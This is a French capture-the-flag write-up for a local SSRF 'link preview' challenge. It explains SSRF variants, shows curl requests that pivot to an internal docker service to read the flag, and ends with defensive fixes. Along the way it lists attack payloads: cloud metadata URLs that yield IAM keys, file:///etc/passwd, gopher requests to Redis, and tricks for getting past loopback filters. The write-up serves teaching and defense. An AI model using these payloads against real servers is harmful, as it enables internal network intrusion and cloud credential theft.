# Le Héraut Naïf — SSRF (Server-Side Request Forgery)

Challenge cible : **http://localhost:5005/** (Aperçu de lien). Il existe aussi un service `ssrf-internal`, **non exposé au host**, joignable uniquement depuis le réseau docker.

## Résumé

Une fonctionnalité serveur fait une requête HTTP vers une URL que TU contrôles (ici "aperçu de lien"). Le serveur a souvent accès à des ressources que toi, depuis l'extérieur, n'as pas : réseau interne, API de métadonnées cloud, services d'admin non exposés. En lui faisant demander CETTE URL-là à ta place, tu "pivotes" à travers lui — le serveur devient ton proxy vers son propre réseau privé.

## Sous-types

### SSRF basique (réponse visible)
La réponse de la requête pivotée est renvoyée telle quelle dans la page — c'est le cas de ce challenge : le JSON du service interne apparaît directement.

### SSRF aveugle (blind)
Le serveur fait bien la requête, mais ne renvoie jamais son résultat. On confirme via le délai de réponse, ou en pointant vers un domaine qu'on contrôle (Burp Collaborator, interactsh) pour voir si une requête DNS/HTTP arrive — sans jamais lire la réponse.

### DNS rebinding
Contourne un filtre qui valide l'IP au moment de la résolution DNS : le domaine résout d'abord vers une IP publique (passe le filtre), puis, entre la validation et la requête réelle, le TTL DNS très court fait pointer le même nom vers `127.0.0.1` ou une IP interne. Nécessite un serveur DNS contrôlé par l'attaquant.

### SSRF vers les métadonnées cloud
Cible spécifiquement `169.254.169.254` (AWS/DigitalOcean/Azure) ou `metadata.google.internal` : ces endpoints, accessibles sans authentification depuis l'intérieur d'une instance cloud, renvoient souvent des identifiants temporaires (clés IAM) — un SSRF dans une app hébergée sur AWS peut ainsi mener à une prise de contrôle complète du compte cloud.

## 1. Confirmer la vulnérabilité

```bash
curl -s "http://localhost:5005/?url=http://example.com"
```

Le contenu de la page distante apparaît dans la réponse → le serveur fait bien des requêtes sortantes pour toi.

## 2. Pivoter vers le réseau interne

Le service `ssrf-internal` tourne sur le réseau docker, accessible par son nom de service (`ssrf-internal`) depuis `ssrf-public`, mais pas depuis ta machine :

```bash
curl -s "http://localhost:5005/?url=http://ssrf-internal:5000/internal/status"
curl -s "http://localhost:5005/?url=http://ssrf-internal:5000/internal/flag"
```

Le flag est renvoyé dans le JSON.

## 3. Cibles classiques en dehors de ce challenge (connaissances générales)

```
http://127.0.0.1/                          # service local au serveur lui-même
http://169.254.169.254/latest/meta-data/   # métadonnées AWS EC2 (clés IAM temporaires !)
http://169.254.169.254/metadata/v1/        # DigitalOcean
http://metadata.google.internal/           # GCP (nécessite souvent un header Metadata-Flavor: Google)
http://localhost:6379/                     # redis interne sans auth
file:///etc/passwd                          # si le schéma file:// n'est pas bloqué
gopher://127.0.0.1:6379/_...               # SSRF -> protocole gopher pour parler à redis/memcached brut
```

## 4. Contourner un filtre d'URL naïf

Si l'appli bloque juste la chaîne "localhost" ou "127.0.0.1" :

```
http://127.1/
http://0.0.0.0/
http://[::1]/                       # IPv6 loopback
http://0x7f000001/                  # 127.0.0.1 en hexadécimal
http://2130706433/                  # 127.0.0.1 en décimal
http://localtest.me/                # résout vers 127.0.0.1 publiquement
http://attacker.tld@127.0.0.1/      # trompe un parsing d'URL naïf
http://127.0.0.1.nip.io/            # wildcard DNS vers l'IP indiquée
# redirection HTTP : héberger une URL qui 302 vers la cible interne,
# si le serveur suit les redirections sans revalider le nouvel hôte
```

## 5. Outils

```bash
# Burp Collaborator / interactsh pour détecter un SSRF "blind" (pas de reponse visible)
curl -s "http://localhost:5005/?url=http://TON-SOUS-DOMAINE.oast.site/"

# ssrfmap pour automatiser l'exploitation une fois confirmée
ssrfmap -r request.txt -p url -m readfiles
```

## Défense

- Liste blanche stricte de domaines/IPs autorisés pour les requêtes sortantes serveur — la correction du challenge serait :

```python
from urllib.parse import urlparse
ALLOWED_HOSTS = {"example.com", "wikipedia.org"}
host = urlparse(url).hostname
if host not in ALLOWED_HOSTS:
    abort(400)
```

- Bloquer les plages d'IP privées/loopback/link-local (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8`, `169.254.0.0/16`) **au niveau réseau** (pare-feu sortant), pas seulement en filtrant la chaîne — ça couvre aussi les notations alternatives (hex, décimal, IPv6).
- Désactiver les redirections HTTP automatiques, ou revalider la cible après chaque redirection (sinon un 302 contourne toute liste blanche faite une seule fois).
- Isoler le service qui fait les requêtes sortantes dans son propre segment réseau, sans accès direct aux services internes sensibles (défense en profondeur si un contournement passe quand même).
